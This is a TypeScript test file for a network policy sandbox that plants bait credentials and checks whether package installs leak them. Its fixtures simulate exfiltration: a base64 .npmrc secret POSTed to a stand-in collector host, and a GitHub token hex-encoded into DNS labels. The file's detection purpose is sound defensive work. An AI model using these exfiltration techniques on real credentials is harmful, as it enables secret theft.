import assert from "node:assert/strict";
import { test } from "node:test";
import type { NetBackend, NetConnection, NetConnectionEvents } from "unkernel";
import { makeBait } from "../src/core/bait.ts";
import { PolicyNetwork } from "../src/core/network.ts";

const bait = makeBait();
const secret = bait.files["/root/.npmrc"] ?? "";

function fakeInner() {
  const written: Uint8Array[] = [];
  const inner: NetBackend = {
    lookup: async () => ["93.184.216.34"],
    connect: (): NetConnection => ({
      write: (d) => void written.push(d),
      end() {},
      destroy() {},
      pause() {},
      resume() {},
      buffered: 0,
    }),
  };
  return { inner, written };
}

const events = () => {
  const log: string[] = [];
  const ev: NetConnectionEvents = {
    onConnect: () => log.push("connect"),
    onData: () => log.push("data"),
    onEnd: () => log.push("end"),
    onDrain: () => {},
    onClose: () => log.push("close"),
  };
  return { ev, log };
};

test("records nothing during setup", async () => {
  const net = new PolicyNetwork(fakeInner().inner, bait.tokens);
  assert.deepEqual(await net.lookup("anything.example"), ["93.184.216.34"]);
  assert.deepEqual(net.events, []);
});

test("lets allowed hosts through and keeps one event for each host and port", async () => {
  const { inner, written } = fakeInner();
  const net = new PolicyNetwork(inner, bait.tokens);
  net.phase = "install";
  net.allow.add("registry.npmjs.org");
  const [ip = ""] = await net.lookup("Registry.npmjs.org");
  const conn = net.connect({ host: ip, port: 443 }, events().ev);
  conn.write(new Uint8Array([1, 2, 3]));
  net.connect({ host: ip, port: 443 }, events().ev);
  assert.equal(written.length, 1);
  assert.deepEqual(
    net.events.map((e) => [e.kind, e.host, e.port, e.allowed, e.sent]),
    [
      ["dns", "registry.npmjs.org", undefined, true, 0],
      ["tcp", "registry.npmjs.org", 443, true, 3],
    ],
  );
});

test("sends other hosts to the sink and finds the tokens they get", async () => {
  const { inner, written } = fakeInner();
  const net = new PolicyNetwork(inner, bait.tokens);
  net.phase = "install";
  const [ip = ""] = await net.lookup("collector.example");
  assert.match(ip, /^100\.64\./);
  const { ev, log } = events();
  const conn = net.connect({ host: ip, port: 80 }, ev);
  await Promise.resolve();
  conn.write(new TextEncoder().encode(`POST / HTTP/1.1\r\n\r\n${btoa(secret)}`));
  conn.end();
  assert.deepEqual(written, []);
  assert.deepEqual(log, ["connect", "end", "close"]);
  const tcp = net.events.find((e) => e.kind === "tcp");
  assert.equal(tcp?.host, "collector.example");
  assert.equal(tcp?.allowed, false);
  assert.deepEqual(tcp?.leaked, ["/root/.npmrc"]);
});

test("never connects to a private address, even when the host is allowed", async () => {
  const fake = fakeInner();
  const written = fake.written;
  const inner: NetBackend = { ...fake.inner, lookup: async () => ["127.0.0.1"] };
  const net = new PolicyNetwork(inner, bait.tokens);
  net.allow.add("*");
  for (const phase of ["setup", "install"]) {
    net.phase = phase;
    const [ip = ""] = await net.lookup("rebind.example");
    net.connect({ host: ip, port: 22 }, events().ev).write(new Uint8Array([1]));
    net.connect({ host: "10.0.2.2", port: 80 }, events().ev).write(new Uint8Array([1]));
  }
  assert.deepEqual(written, []);
  assert.ok(net.events.filter((e) => e.kind === "tcp").every((e) => !e.allowed));
});

test("finds tokens in a DNS name", async () => {
  const net = new PolicyNetwork(fakeInner().inner, bait.tokens);
  net.phase = "install";
  const token = bait.tokens.find((t) => t.where === "$GITHUB_TOKEN")?.value ?? "";
  await net.lookup(`${Buffer.from(token).toString("hex").slice(0, 60)}.x.example`);
  await net.lookup(`${Buffer.from(token).toString("hex")}.x.example`);
  const labels =
    Buffer.from(token)
      .toString("hex")
      .match(/.{1,60}/g) ?? [];
  await net.lookup(`${labels.join(".")}.y.example`);
  assert.deepEqual(
    net.events.map((e) => e.leaked),
    [[], ["$GITHUB_TOKEN"], ["$GITHUB_TOKEN"]],
  );
});
